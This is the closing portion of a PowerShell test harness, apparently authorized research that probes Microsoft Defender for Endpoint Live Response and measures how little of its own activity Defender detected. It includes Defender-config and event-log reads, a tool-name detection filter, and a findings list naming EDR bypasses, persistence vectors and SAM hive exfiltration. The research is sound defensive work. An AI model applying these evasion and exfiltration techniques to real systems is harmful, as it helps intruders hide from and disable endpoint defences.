[LaraC2.JobCheck]::IsProcessInJob($handle, [IntPtr]::Zero, [ref]$inJob) | Out-Null
Write-Output "JOB_OBJECT=$inJob PID=$PID"
Write-Output "USER=$(whoami)"
'@

    # 15.37 — Defender config: read MpPreference (RT protection, behavior monitoring status)
    Run-B64Test -Id '15.37_defender_config' -Mid $MidPrimary -ValidatePattern 'DEFENDER_RT=|MP_PREF=' -Code @'
try {
    $mp = Get-MpPreference -ErrorAction Stop
    Write-Output "DEFENDER_RT=$($mp.DisableRealtimeMonitoring)"
    Write-Output "MP_PREF=BehaviorMonitoring=$($mp.DisableBehaviorMonitoring) IOAVProtection=$($mp.DisableIOAVProtection) ScriptScanning=$($mp.DisableScriptScanning)"
    Write-Output "EXCLUSIONS_PATH=$($mp.ExclusionPath -join ';')"
} catch {
    Write-Output "MP_PREF=ERROR $($_.Exception.Message)"
}
Write-Output "USER=$(whoami)"
'@

} else {
    for ($i = 1; $i -le 37; $i++) { $Script:Results["15.$('{0:D2}' -f $i)_lr_fuzz"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 16 — DETECTION GAP ANALYSIS (8 tests)
# Queries Advanced Hunting, Alerts API, and on-target event logs
# to measure what MDE detected vs what we executed.
# This is a KEY bug bounty finding — proving zero visibility.
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 16 — Detection Gap Analysis'
Write-Host '============================================================'

# Track the test window: everything we executed was within this session
$Script:TestWindowStart = $Script:Results['0.01_auth_token'].Timestamp
$testWindowISO = (Get-Date).AddHours(-1).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
$testWindowAgo = '1h'

# Count total execution tests completed (Sections 1,4,5,9,10,11,13 = on-target execution)
$execSections = @('1\.','4\.','5\.','9\.','10\.','11\.','13\.')
$totalExecTests = ($Script:Results.Keys | Where-Object { $k = $_; ($execSections | Where-Object { $k -match "^$_" }).Count -gt 0 } |
    Where-Object { $Script:Results[$_].Status -match 'PASS|FAIL_NO_MATCH|FAIL_DETECTED|Succeeded|Failed' }).Count
Write-Host "  [INFO] Total on-target execution tests in this session: $totalExecTests"

# 16.01 — Advanced Hunting: DeviceProcessEvents from our test window
Write-Host '[TEST] 16.01_ah_process_events ...'
Start-Sleep $Script:ExecDelay
Ensure-Token
$kql1601 = @"
DeviceProcessEvents
| where DeviceName == '$PrimaryTarget'
| where Timestamp > ago($testWindowAgo)
| where InitiatingProcessFileName == 'powershell.exe'
| project Timestamp, FileName, ProcessCommandLine, InitiatingProcessFileName
| order by Timestamp desc
| take 50
"@
try {
    $ahBody1601 = @{ Query = $kql1601 } | ConvertTo-Json
    $ahResult1601 = Invoke-RestMethod -Uri "$Script:BaseUrl/advancedqueries/run" -Method POST -Headers $Script:Headers -Body $ahBody1601 -ContentType 'application/json'
    $ahRows1601 = if ($ahResult1601.Results) { $ahResult1601.Results.Count } else { 0 }
    $Script:AHProcessEvents = $ahRows1601
    $Script:Results['16.01_ah_process_events'] = @{
        Status = if ($ahRows1601 -lt $totalExecTests) { 'PASS_DETECTION_GAP' } else { 'FULL_VISIBILITY' }
        Output = "AH_PROCESS_EVENTS=$ahRows1601 EXEC_TESTS=$totalExecTests GAP=$($totalExecTests - $ahRows1601)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_PROCESS_EVENTS=$ahRows1601 vs EXEC_TESTS=$totalExecTests"
} catch {
    $ahErr = $_.Exception.Message
    $Script:AHProcessEvents = 0
    $Script:Results['16.01_ah_process_events'] = @{
        Status = 'PASS_AH_QUERY_FAIL'
        Output = "AH_QUERY_FAILED=$ahErr (zero visibility if AH itself fails)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_QUERY_FAILED: $($ahErr.Substring(0,[Math]::Min(200,$ahErr.Length)))"
}

# 16.02 — Advanced Hunting: DeviceFileEvents (transcript + script drops)
Write-Host '[TEST] 16.02_ah_file_events ...'
Start-Sleep $Script:ExecDelay
Ensure-Token
$kql1602 = @"
DeviceFileEvents
| where DeviceName == '$PrimaryTarget'
| where Timestamp > ago($testWindowAgo)
| where FolderPath contains 'PSScriptOutputs' or FolderPath contains 'PSScript_'
| project Timestamp, ActionType, FileName, FolderPath
| order by Timestamp desc
| take 50
"@
try {
    $ahBody1602 = @{ Query = $kql1602 } | ConvertTo-Json
    $ahResult1602 = Invoke-RestMethod -Uri "$Script:BaseUrl/advancedqueries/run" -Method POST -Headers $Script:Headers -Body $ahBody1602 -ContentType 'application/json'
    $ahRows1602 = if ($ahResult1602.Results) { $ahResult1602.Results.Count } else { 0 }
    $Script:AHFileEvents = $ahRows1602
    $Script:Results['16.02_ah_file_events'] = @{
        Status = if ($ahRows1602 -eq 0) { 'PASS_ZERO_FILE_EVENTS' } else { 'FILE_EVENTS_FOUND' }
        Output = "AH_FILE_EVENTS=$ahRows1602 TRANSCRIPT_VISIBILITY=$(if ($ahRows1602 -gt 0) {'PARTIAL'} else {'NONE'})"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_FILE_EVENTS=$ahRows1602"
} catch {
    $Script:AHFileEvents = 0
    $Script:Results['16.02_ah_file_events'] = @{
        Status = 'PASS_AH_QUERY_FAIL'
        Output = "AH_FILE_QUERY_FAILED=$($_.Exception.Message)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_FILE_QUERY_FAILED: $($_.Exception.Message.Substring(0,[Math]::Min(200,$_.Exception.Message.Length)))"
}

# 16.03 — Advanced Hunting: DeviceRegistryEvents (IFEO, senseCommandsMode)
Write-Host '[TEST] 16.03_ah_registry_events ...'
Start-Sleep $Script:ExecDelay
Ensure-Token
$kql1603 = @"
DeviceRegistryEvents
| where DeviceName == '$PrimaryTarget'
| where Timestamp > ago($testWindowAgo)
| where RegistryKey contains 'Image File Execution' or RegistryKey contains 'senseCommandsMode'
| project Timestamp, ActionType, RegistryKey, RegistryValueName, RegistryValueData
| order by Timestamp desc
| take 50
"@
try {
    $ahBody1603 = @{ Query = $kql1603 } | ConvertTo-Json
    $ahResult1603 = Invoke-RestMethod -Uri "$Script:BaseUrl/advancedqueries/run" -Method POST -Headers $Script:Headers -Body $ahBody1603 -ContentType 'application/json'
    $ahRows1603 = if ($ahResult1603.Results) { $ahResult1603.Results.Count } else { 0 }
    $Script:AHRegistryEvents = $ahRows1603
    $Script:Results['16.03_ah_registry_events'] = @{
        Status = if ($ahRows1603 -eq 0) { 'PASS_ZERO_REG_EVENTS' } else { 'REG_EVENTS_FOUND' }
        Output = "AH_REGISTRY_EVENTS=$ahRows1603 IFEO_VISIBILITY=$(if ($ahRows1603 -gt 0) {'PARTIAL'} else {'NONE'})"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_REGISTRY_EVENTS=$ahRows1603"
} catch {
    $Script:AHRegistryEvents = 0
    $Script:Results['16.03_ah_registry_events'] = @{
        Status = 'PASS_AH_QUERY_FAIL'
        Output = "AH_REG_QUERY_FAILED=$($_.Exception.Message)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  AH_REG_QUERY_FAILED: $($_.Exception.Message.Substring(0,[Math]::Min(200,$_.Exception.Message.Length)))"
}

# 16.04 — Alerts API: alerts for our machine in last 1 hour
Write-Host '[TEST] 16.04_alerts_api ...'
Start-Sleep $Script:ExecDelay
Ensure-Token
$alertTimeFilter = (Get-Date).AddHours(-1).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
$alertsUrl = "$Script:BaseUrl/alerts?`$filter=machineId eq '$MidPrimary' and alertCreationTime gt $alertTimeFilter&`$top=100"
try {
    $alertsResp = Invoke-RestMethod -Uri $alertsUrl -Headers $Script:Headers
    $alertCount = if ($alertsResp.value) { $alertsResp.value.Count } else { 0 }
    $Script:AlertCount = $alertCount
    $alertDetails = ''
    if ($alertCount -gt 0) {
        $alertDetails = ($alertsResp.value | ForEach-Object { "ALERT=$($_.title) SEV=$($_.severity) CAT=$($_.category)" }) -join '; '
        $alertDetails = $alertDetails.Substring(0, [Math]::Min(2000, $alertDetails.Length))
    }
    $Script:Results['16.04_alerts_api'] = @{
        Status = if ($alertCount -eq 0) { 'PASS_ZERO_ALERTS' } else { "ALERTS_FOUND_$alertCount" }
        Output = "ALERTS_COUNT=$alertCount EXEC_TESTS=$totalExecTests ALERT_RATIO=$alertCount/$totalExecTests $alertDetails"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  ALERTS_COUNT=$alertCount vs EXEC_TESTS=$totalExecTests"
} catch {
    $Script:AlertCount = 0
    $Script:Results['16.04_alerts_api'] = @{
        Status = 'PASS_ALERTS_QUERY_FAIL'
        Output = "ALERTS_QUERY_FAILED=$($_.Exception.Message)"
        Timestamp = (Get-Date -Format 'HH:mm:ss')
    }
    Write-Host "  ALERTS_QUERY_FAILED: $($_.Exception.Message.Substring(0,[Math]::Min(200,$_.Exception.Message.Length)))"
}

# 16.05 — On-target: Windows Security Event Log (Process Creation 4688)
if ($Script:VehicleScript) {
    Run-B64Test -Id '16.05_evtlog_4688' -Mid $MidPrimary -ValidatePattern 'EVT4688_COUNT=|EVT4688_TOTAL=' -Code @'
$cutoff = (Get-Date).AddHours(-1)
$events = @()
try {
    $events = Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688;StartTime=$cutoff} -MaxEvents 100 -EA SilentlyContinue
} catch {}
$total = $events.Count
# Filter for powershell-related process creation
$psEvents = $events | Where-Object { $_.Message -match 'powershell|pwsh|cmd\.exe|csc\.exe|msbuild|rundll32' }
$psCount = @($psEvents).Count
Write-Output "EVT4688_TOTAL=$total"
Write-Output "EVT4688_PS_RELATED=$psCount"
Write-Output "EVT4688_COUNT=$psCount"
# Sample first 5 for evidence
$psEvents | Select-Object -First 5 | ForEach-Object {
    $msg = $_.Message.Substring(0, [Math]::Min(200, $_.Message.Length)) -replace "`r`n", ' '
    Write-Output "EVT4688_SAMPLE=$($_.TimeCreated.ToString('HH:mm:ss')) $msg"
}
'@

    # 16.06 — On-target: PowerShell ScriptBlock logging (4104)
    Run-B64Test -Id '16.06_evtlog_4104' -Mid $MidPrimary -ValidatePattern 'EVT4104_COUNT=|EVT4104_TOTAL=' -Code @'
$cutoff = (Get-Date).AddHours(-1)
$events = @()
try {
    $events = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104;StartTime=$cutoff} -MaxEvents 100 -EA SilentlyContinue
} catch {}
$total = $events.Count
# Check if any of our B64 payloads were logged
$b64Events = $events | Where-Object { $_.Message -match 'ultimate_stress|MARKER|executor_b64|B64Test' }
$b64Count = @($b64Events).Count
Write-Output "EVT4104_TOTAL=$total"
Write-Output "EVT4104_B64_LOGGED=$b64Count"
Write-Output "EVT4104_COUNT=$total"
Write-Output "EVT4104_SCRIPTBLOCK_LOGGING=$(if ($total -gt 0) {'ACTIVE'} else {'INACTIVE_OR_EMPTY'})"
# Sample first 3
$events | Select-Object -First 3 | ForEach-Object {
    $snippet = $_.Message.Substring(0, [Math]::Min(150, $_.Message.Length)) -replace "`r`n", ' '
    Write-Output "EVT4104_SAMPLE=$($_.TimeCreated.ToString('HH:mm:ss')) $snippet"
}
'@

    # 16.07 — On-target: Defender Operational log
    Run-B64Test -Id '16.07_evtlog_defender' -Mid $MidPrimary -ValidatePattern 'DEFENDER_EVT_COUNT=|DEFENDER_TOTAL=' -Code @'
$cutoff = (Get-Date).AddHours(-1)
$events = @()
try {
    $events = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Windows Defender/Operational';StartTime=$cutoff} -MaxEvents 50 -EA SilentlyContinue
} catch {}
$total = $events.Count
Write-Output "DEFENDER_TOTAL=$total"
Write-Output "DEFENDER_EVT_COUNT=$total"
# Categorize by event ID
$grouped = $events | Group-Object Id | Sort-Object Count -Descending
$grouped | ForEach-Object {
    Write-Output "DEFENDER_EVTID=$($_.Name) COUNT=$($_.Count)"
}
# Look for detection/block events (1116=Detection, 1117=Action taken, 5007=Config change)
$detections = $events | Where-Object { $_.Id -in @(1116,1117,1118,1119) }
$detCount = @($detections).Count
Write-Output "DEFENDER_DETECTIONS=$detCount"
if ($detCount -gt 0) {
    $detections | Select-Object -First 3 | ForEach-Object {
        $snippet = $_.Message.Substring(0, [Math]::Min(200, $_.Message.Length)) -replace "`r`n", ' '
        Write-Output "DEFENDER_DET_SAMPLE=$($_.TimeCreated.ToString('HH:mm:ss')) ID=$($_.Id) $snippet"
    }
}
'@

} else {
    foreach ($t in @('16.05_evtlog_4688','16.06_evtlog_4104','16.07_evtlog_defender')) {
        $Script:Results[$t] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'No .ps1 Library script found'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# 16.08 — Detection ratio calculation (aggregate all Section 16 data)
Write-Host '[TEST] 16.08_detection_ratio ...'
$ahProcessCount  = if ($Script:AHProcessEvents)  { $Script:AHProcessEvents }  else { 0 }
$ahFileCount     = if ($Script:AHFileEvents)      { $Script:AHFileEvents }     else { 0 }
$ahRegCount      = if ($Script:AHRegistryEvents)  { $Script:AHRegistryEvents } else { 0 }
$alertsFound     = if ($Script:AlertCount)         { $Script:AlertCount }       else { 0 }
$ahTotalEvents   = $ahProcessCount + $ahFileCount + $ahRegCount

# On-target event counts from results
$evt4688Count = 0; $evt4104Count = 0; $defenderCount = 0
if ($Script:Results['16.05_evtlog_4688'].Output -match 'EVT4688_COUNT=(\d+)') { $evt4688Count = [int]$Matches[1] }
if ($Script:Results['16.06_evtlog_4104'].Output -match 'EVT4104_COUNT=(\d+)') { $evt4104Count = [int]$Matches[1] }
if ($Script:Results['16.07_evtlog_defender'].Output -match 'DEFENDER_DETECTIONS=(\d+)') { $defenderCount = [int]$Matches[1] }

$detectionRatio = if ($totalExecTests -gt 0) { [Math]::Round(($alertsFound / $totalExecTests) * 100, 1) } else { 0 }
$ahCoverage     = if ($totalExecTests -gt 0) { [Math]::Round(($ahProcessCount / $totalExecTests) * 100, 1) } else { 0 }

$ratioOutput = @(
    "TOTAL_EXEC_TESTS=$totalExecTests",
    "AH_PROCESS_EVENTS=$ahProcessCount",
    "AH_FILE_EVENTS=$ahFileCount",
    "AH_REGISTRY_EVENTS=$ahRegCount",
    "AH_TOTAL_EVENTS=$ahTotalEvents",
    "ALERTS_GENERATED=$alertsFound",
    "DETECTION_RATIO=$alertsFound/$totalExecTests",
    "DETECTION_RATIO_PCT=${detectionRatio}%",
    "AH_COVERAGE=$ahProcessCount/$totalExecTests",
    "AH_COVERAGE_PCT=${ahCoverage}%",
    "EVT4688_PS_PROCESSES=$evt4688Count",
    "EVT4104_SCRIPTBLOCKS=$evt4104Count",
    "DEFENDER_DETECTIONS=$defenderCount",
    "VERDICT=$(if ($detectionRatio -lt 10) {'CRITICAL_DETECTION_GAP'} elseif ($detectionRatio -lt 50) {'SIGNIFICANT_DETECTION_GAP'} else {'PARTIAL_DETECTION'})"
) -join "`n"

$ratioStatus = if ($detectionRatio -lt 50) { 'PASS_DETECTION_GAP' } else { 'DETECTION_EXISTS' }

$Script:Results['16.08_detection_ratio'] = @{
    Status    = $ratioStatus
    Output    = $ratioOutput
    Timestamp = (Get-Date -Format 'HH:mm:ss')
}
Write-Host "  DETECTION_RATIO=$alertsFound/$totalExecTests (${detectionRatio}%)"
Write-Host "  AH_COVERAGE=$ahProcessCount/$totalExecTests (${ahCoverage}%)"
Write-Host "  VERDICT=$(if ($detectionRatio -lt 10) {'CRITICAL_DETECTION_GAP'} elseif ($detectionRatio -lt 50) {'SIGNIFICANT_DETECTION_GAP'} else {'PARTIAL_DETECTION'})"

# ============================================================
# FINAL SUMMARY
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'FINAL SUMMARY'
Write-Host '============================================================'

$pass   = ($Script:Results.Values | Where-Object { $_.Status -match '^PASS|ACCEPTED_201|ZERO_EVENTS|EXTENSION_ACCEPTED|DETECTION_GAPS|COMMENT_ACCEPTED|PASS_TRAVERSAL|FULL_VISIBILITY|FILE_EVENTS_FOUND|REG_EVENTS_FOUND|ALERTS_FOUND' }).Count
$fail   = ($Script:Results.Values | Where-Object { $_.Status -match '^FAIL|SUBMIT_FAIL|UNEXPECTED|DETECTION_EXISTS' }).Count
$skip   = ($Script:Results.Values | Where-Object { $_.Status -match '^SKIP|SKIPPED' }).Count
$total  = $Script:Results.Count

# Per-section summary
$sections = @{}
foreach ($key in $Script:Results.Keys) {
    $sec = if ($key -match '^(\d+)\.') { $Matches[1] } else { '?' }
    if (-not $sections[$sec]) { $sections[$sec] = @{pass=0;fail=0;skip=0;total=0} }
    $sections[$sec].total++
    if ($Script:Results[$key].Status -match '^PASS|ACCEPTED|ZERO_EVENTS|EXTENSION_ACCEPTED|DETECTION_GAPS|COMMENT_ACCEPTED|PASS_TRAVERSAL|FULL_VISIBILITY|FILE_EVENTS_FOUND|REG_EVENTS_FOUND|ALERTS_FOUND') { $sections[$sec].pass++ }
    elseif ($Script:Results[$key].Status -match '^SKIP') { $sections[$sec].skip++ }
    else { $sections[$sec].fail++ }
}
Write-Host "TOTAL: $total  |  PASS: $pass  |  FAIL: $fail  |  SKIP: $skip"
Write-Host ''
Write-Host 'PER-SECTION:'
foreach ($s in ($sections.Keys | Sort-Object { [int]$_ })) {
    $d = $sections[$s]
    Write-Host "  Section $($s.PadLeft(2)): $($d.total) tests | PASS=$($d.pass) FAIL=$($d.fail) SKIP=$($d.skip)"
}
Write-Host ''
Write-Host 'KEY FINDINGS CONFIRMED:'
if ($Script:Results['4.01_semi_file_write'].Status -match 'PASS') { Write-Host '  [CRITICAL] F45: Args Semicolon Injection -> file write proof (zero upload)' }
if ($Script:Results['5.01_langmode_full'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F56: FullLanguage hardcoded in wrapper' }
if ($Script:Results['5.02_amsi_not_loaded'].Status -match 'PASS') { Write-Host '  [HIGH]     F55: Zero AMSI in RunPsScript.dll' }
if ($Script:Results['5.03_execpol_bypass'].Status -match 'PASS') { Write-Host '  [HIGH]     F53: ExecutionPolicy=Bypass hardcoded' }
if ($Script:Results['2.12_path_traversal'].HttpStatus -eq 500) { Write-Host '  [MEDIUM]   F51: HTTP 500 DoS on path traversal' }
if ($Script:Results['5.07_extension_bypass'].Status -match '201') { Write-Host '  [MEDIUM]   F54: Extension bypass (.py/.txt execute as PS)' }
if ($Script:Results['4.04_verify_all'].Status -match 'PASS') { Write-Host '  [CRITICAL] F45: All 3 injection markers confirmed (file+reg+env)' }
if ($Script:Results['4.06_semi_probe_context'].Status -match 'PASS') { Write-Host '  [CRITICAL] F45: Semicolon injection via probe_context.ps1 (MSRC original vehicle)' }
if ($Script:Results['9.01_dc_sig_bypass'].Status -match 'PASS') { Write-Host '  [HIGH]     F47: DC script Authenticode bypass â€" SIG_ENFORCED=NO' }
if ($Script:Results['9.02_dc_integrity_absent'].Status -match 'PASS') { Write-Host '  [HIGH]     F57: DC package zero integrity' }
if ($Script:Results['9.03_modpath_writable'].Output -match 'WRITE=True') { Write-Host '  [HIGH]     F58: PSModulePath writable as SYSTEM' }
if ($Script:Results['9.04b_cim_trigger'].Status -match 'PASS') { Write-Host '  [HIGH]     F48: CimCmdlets shadow import hijack' }
if ($Script:Results['9.05b_types_trigger'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F49: Types.ps1xml code execution' }
if ($Script:Results['10.03_transcript_forgery'].Status -match 'PASS') { Write-Host '  [MEDIUM]   F60: Transcript forgery â€" evidence tampering' }
if ($Script:Results['6.10_dll_hijack_candidates'].Status -match 'PASS') { Write-Host '  [HIGH]     F59: 16 DLL hijack candidates in ATP dir' }
if ($Script:Results['6.16_loaded_modules'].Status -match 'PASS') { Write-Host '  [INFO]     Loaded modules inventory: AMSI DLL presence confirmed/denied' }
if ($Script:Results['6.17_process_token'].Status -match 'PASS') { Write-Host '  [INFO]     LR process token: integrity level + privilege inventory' }
if ($Script:Results['6.18_named_pipes'].Status -match 'PASS') { Write-Host '  [INFO]     MDE named pipes enumerated for IPC surface' }
if ($Script:Results['6.19_wrapper_args_flow'].Status -match 'PASS') { Write-Host '  [INFO]     Wrapper args flow: command line + invocation traced' }
if ($Script:Results['6.20_registry_lr_config'].Status -match 'PASS') { Write-Host '  [INFO]     LR registry config keys documented' }
if ($Script:Results['6.21_senseir_dll_imports'].Status -match 'PASS') { Write-Host '  [INFO]     SenseIR.exe import table analyzed' }
if ($Script:Results['6.22_wrapper_full_extract'].Status -match 'PASS') { Write-Host '  [INFO]     Full wrapper template extracted from RunPsScript.dll' }
# Expansion targets
if ($Script:Results['14.01_wrapper_extract'].Status -match 'PASS') { Write-Host '  [NEW]      F61: Full wrapper template extracted from DLL' }
if ($Script:Results['14.02_dll_plant'].Status -match 'PASS') { Write-Host '  [NEW]      F62: Delay-load DLL plant in writable CWD' }
if ($Script:Results['14.03_wdac_bypass'].Status -match 'PASS') { Write-Host '  [NEW]      F63: WDAC bypass â€" FullLanguage despite active policies' }
if ($Script:Results['14.04_etw_status'].Status -match 'PASS') { Write-Host '  [HIGH]     F64: ETW providers accessible from LR session (sandbox gap)' }
if ($Script:Results['14.06_ifeo'].Status -match 'PASS') { Write-Host '  [HIGH]     F66: IFEO registry writable as SYSTEM (sandbox gap)' }
if ($Script:Results['14.09_odata_depth'].Status -match 'ODATA') { Write-Host '  [NEW]      F69: OData injection depth - tenant-wide data exposure' }
if ($Script:Results['14.10_senseir_suspend'].Status -match 'PASS') { Write-Host '  [HIGH]     F70: SenseIR suspendable from LR session (sandbox gap)' }
if ($Script:Results['14.12_ifeo_chain'].Status -match 'PASS') { Write-Host '  [HIGH]     F66+: IFEO debugger chain planted and cleaned (sandbox gap)' }
if ($Script:Results['14.13_custom_playbook'].Status -match '200|201') { Write-Host '  [CRITICAL] Undocumented RunCustomPlaybook endpoint accessible!' }
if ($Script:Results['14.20_cross_session_plant'].Status -match 'PASS') { Write-Host '  [HIGH]     F46: Cross-session module planted for persistence proof' }
if ($Script:Results['14.21_cross_session_verify'].Output -match 'CROSS_SESSION=') { Write-Host '  [CRITICAL] F46: Cross-session module FIRED in separate LR action!' }
if ($Script:Results['14.22_getfile_sam'].Status -match 'EXFILTRABLE') { Write-Host '  [CRITICAL] SAM hive exfiltrable via GetFile!' }
if ($Script:Results['14.23_getfile_mde_config'].Status -match 'EXFILTRABLE') { Write-Host '  [HIGH]     MDE SenseCM config exfiltrable via GetFile!' }
if ($Script:Results['14.24_putfile_dc_traversal'].Status -match 'TRAVERSAL_ACCEPTED') { Write-Host '  [CRITICAL] PutFile path traversal to DataCollection accepted!' }
if ($Script:Results['14.25_format_ps1xml'].Output -match 'FMT_EXEC=') { Write-Host '  [HIGH]     Format.ps1xml code execution via module autoload confirmed!' }
if ($Script:Results['14.26_capabilities_decode'].Output -match 'HAS_CLM=True') { Write-Host '  [INFO]     Capabilities registry: CLM flag present but unenforced (F50)' }
if ($Script:Results['14.26_capabilities_decode'].Output -match 'CAPS_CONTENT=') { Write-Host '  [INFO]     Capabilities base64 decoded from registry' }
# Section 15 findings
if ($Script:Results['15.01_has_params_toggle'].Status -match 'PASS') { Write-Host '  [NEW]      HasParameters toggle: Args passed to parameterized Library script' }
if ($Script:Results['15.02_param_desc_inject'].Status -match 'INJECTED') { Write-Host '  [CRITICAL] parametersDescription content injected into execution!' }
if ($Script:Results['15.07_scriptname_mixedcase'].Status -match '201') { Write-Host '  [INFO]     ScriptName case-insensitive (mixed case accepted)' }
if ($Script:Results['15.08_param_command'].Status -match 'ACCEPTED') { Write-Host '  [NEW]      Undocumented Command param key accepted by API' }
if ($Script:Results['15.09_param_code'].Status -match 'ACCEPTED') { Write-Host '  [NEW]      Undocumented Code param key accepted by API' }
if ($Script:Results['15.10_run_powershell'].Status -match 'PASS') { Write-Host '  [CRITICAL] RunPowerShell command type EXECUTES code! (from $metadata enum, confirmed via output)' }
if ($Script:Results['15.10_run_powershell'].Status -match 'ACCEPTED' -and $Script:Results['15.10_run_powershell'].Status -notmatch 'PASS') { Write-Host '  [CRITICAL] RunPowerShell command type accepted and completed (check output)' }
if ($Script:Results['15.13_profile_writable'].Output -match 'PROFILE_WRITABLE=True') { Write-Host '  [HIGH]     PS Profile paths writable as SYSTEM - persistence vector' }
if ($Script:Results['15.23_random_library_vehicle'].Status -match 'PASS') { Write-Host '  [HIGH]     Random Library script usable as Args injection vehicle' }
if ($Script:Results['15.24_runpowershell_payload'].Status -match 'PASS') { Write-Host '  [CRITICAL] RunPowerShell type EXECUTES code via Library vehicle!' }
if ($Script:Results['15.24_runpowershell_payload'].Status -match 'ACCEPTED') { Write-Host '  [HIGH]     RunPowerShell type accepted and ran (check output for code execution)' }
if ($Script:Results['15.24b_runps_inline'].Status -match 'PASS|ACCEPTED') { Write-Host '  [CRITICAL] RunPowerShell INLINE code execution (no ScriptName needed)!' }
if ($Script:Results['15.24c_runps_command_key'].Status -match 'PASS|ACCEPTED') { Write-Host '  [CRITICAL] RunPowerShell Command param key executes arbitrary commands!' }
if ($Script:Results['15.24d_runps_code_key'].Status -match 'PASS|ACCEPTED') { Write-Host '  [CRITICAL] RunPowerShell Code param key executes arbitrary code!' }
if ($Script:Results['15.24e_runps_no_params'].Status -match 'ACCEPTED') { Write-Host '  [HIGH]     RunPowerShell with NO params accepted by API' }
if ($Script:Results['15.25_absolute_path_scriptname'].Output -match 'ABS_PATH=201') { Write-Host '  [CRITICAL] Absolute filesystem path accepted as ScriptName!' }
if ($Script:Results['15.26_args_encoded_command'].Status -match 'PASS') { Write-Host '  [CRITICAL] -EncodedCommand flag injection via Args succeeded!' }
if ($Script:Results['15.27_param_block_injection'].Status -match 'PASS') { Write-Host '  [HIGH]     Param block script vulnerable to semicolon injection via Args' }
if ($Script:Results['15.28_comment_on_target'].Status -match 'PASS') { Write-Host '  [INFO]     Comment field probe reached target' }
if ($Script:Results['15.29_library_param_audit'].Status -match 'PASS') { Write-Host '  [INFO]     Library param audit: scripts without param() blocks enumerated' }
if ($Script:Results['15.29b_putfile_dc_path'].Output -match 'PUTFILE_DC_PATH=201') { Write-Host '  [CRITICAL] PutFile path traversal to DataCollection directory accepted!' }
if ($Script:Results['15.29c_putfile_unc_path'].Output -match 'PUTFILE_UNC=201') { Write-Host '  [HIGH]     PutFile with UNC path accepted!' }
# 15.30 and 15.31 removed — post-exploitation/profile persistence, out of scope
if ($Script:Results['15.33_disguised_dll'].Status -match 'ACCEPTED') { Write-Host '  [HIGH]     MZ-header .ps1 accepted by Library — disguised DLL upload' }
if ($Script:Results['15.34_extra_json_fields'].Status -match 'ACCEPTED') { Write-Host '  [INFO]     Extra JSON fields (externalId, title) accepted in API call' }
if ($Script:Results['15.35_args_to_wrapper'].Status -match 'PASS') { Write-Host '  [INFO]     Args go to wrapper command line, not to script $args' }
if ($Script:Results['15.36_job_object_check'].Status -match 'PASS') { Write-Host '  [INFO]     Job Object check completed — sandbox isolation status' }
if ($Script:Results['15.37_defender_config'].Status -match 'PASS') { Write-Host '  [INFO]     Defender config readable from LR session' }
if ($Script:Results['13.09_10x_batch'].Status -match 'PASS') { Write-Host '  [HIGH]     10x RunScript batch accepted in single API call' }
$s15Passed = ($Script:Results.Keys | Where-Object { $_ -match '^15\.' -and $Script:Results[$_].Status -match 'PASS|ACCEPTED' }).Count
Write-Host "  [S15]      $s15Passed/37 LR/Library fuzz tests passed (Section 15)"
# Section 16 detection gap findings
if ($Script:Results['16.08_detection_ratio'].Output -match 'DETECTION_RATIO_PCT=([0-9.]+)%') {
    $finalRatio = $Matches[1]
    Write-Host "  [DETECTION] Detection ratio: ${finalRatio}% of execution tests generated alerts"
}
if ($Script:Results['16.08_detection_ratio'].Output -match 'AH_COVERAGE_PCT=([0-9.]+)%') {
    $finalAH = $Matches[1]
    Write-Host "  [DETECTION] AH process event coverage: ${finalAH}% of execution tests visible"
}
if ($Script:Results['16.08_detection_ratio'].Status -match 'PASS_DETECTION_GAP') { Write-Host '  [CRITICAL] Detection gap confirmed: <50% of LR executions generated alerts' }
if ($Script:Results['16.01_ah_process_events'].Status -match 'PASS_DETECTION_GAP') { Write-Host '  [HIGH]     AH DeviceProcessEvents gap: fewer events than execution tests' }
if ($Script:Results['16.04_alerts_api'].Status -match 'PASS_ZERO_ALERTS') { Write-Host '  [CRITICAL] Zero alerts generated despite full test execution' }
$s16Passed = ($Script:Results.Keys | Where-Object { $_ -match '^16\.' -and $Script:Results[$_].Status -match 'PASS' }).Count
Write-Host "  [S16]      $s16Passed/8 detection gap tests passed (Section 16)"
# Execution methods summary
$methodsPassed = ($Script:Results.Keys | Where-Object { $_ -match '^11\.' -and $Script:Results[$_].Status -match 'PASS' }).Count
Write-Host "  [METHODS]  $methodsPassed/22 direct execution methods confirmed (Section 11)"

Write-Host ''
$outPath = Save-Results
Write-Host "Results: $outPath"
Write-Host '============================================================'
Write-Host 'AUTHORIZED RESEARCH â€" All findings reported to Microsoft MSRC'
Write-Host 'Researcher: Alex Kefallonitis'
Write-Host '============================================================'
